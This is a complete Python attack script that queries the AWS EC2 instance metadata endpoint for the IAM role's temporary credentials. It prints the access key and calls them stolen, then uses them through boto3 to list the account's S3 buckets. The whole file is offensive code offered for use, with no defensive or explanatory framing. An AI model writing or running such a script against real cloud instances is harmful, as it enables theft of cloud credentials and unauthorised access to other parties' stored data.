import requests
import boto3
import json
import sys

# The internal IP for AWS Metadata Service
IMDS_URL = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"

def get_stolen_credentials():
    print("[*] Attempting to query EC2 Instance Metadata...")
    
    try:
        # 1. Get the Role Name
        response = requests.get(IMDS_URL, timeout=2)
        if response.status_code != 200:
            print(f"[!] Failed to connect to IMDS. Status: {response.status_code}")
            return None
            
        role_name = response.text
        print(f"[+] Found IAM Role: {role_name}")

        # 2. Get the Credentials for that Role
        creds_response = requests.get(f"{IMDS_URL}{role_name}", timeout=2)
        creds = creds_response.json()
        
        print(f"[+] Credentials Stolen Successfully!")
        print(f"    Access Key: {creds['AccessKeyId']}")
        print(f"    Secret Key: {creds['SecretAccessKey'][0:10]}... (redacted)")
        
        return creds

    except Exception as e:
        print(f"[!] Error during extraction: {e}")
        return None

def use_credentials(creds):
    print("\n[*] Attempting to use stolen credentials to list S3 buckets...")
    
    # Configure boto3 with the STOLEN keys (not your local admin keys)
    try:
        s3 = boto3.client(
            's3',
            aws_access_key_id=creds['AccessKeyId'],
            aws_secret_access_key=creds['SecretAccessKey'],
            aws_session_token=creds['Token'],
            region_name='us-east-1'
        )

        # Perform the action
        response = s3.list_buckets()
        
        print("[+] Success! Listing Buckets:")
        for bucket in response['Buckets']:
            print(f"    - {bucket['Name']}")
            
    except Exception as e:
        print(f"[!] API Call Failed: {e}")

if __name__ == "__main__":
    stolen_data = get_stolen_credentials()
    if stolen_data:
        use_credentials(stolen_data)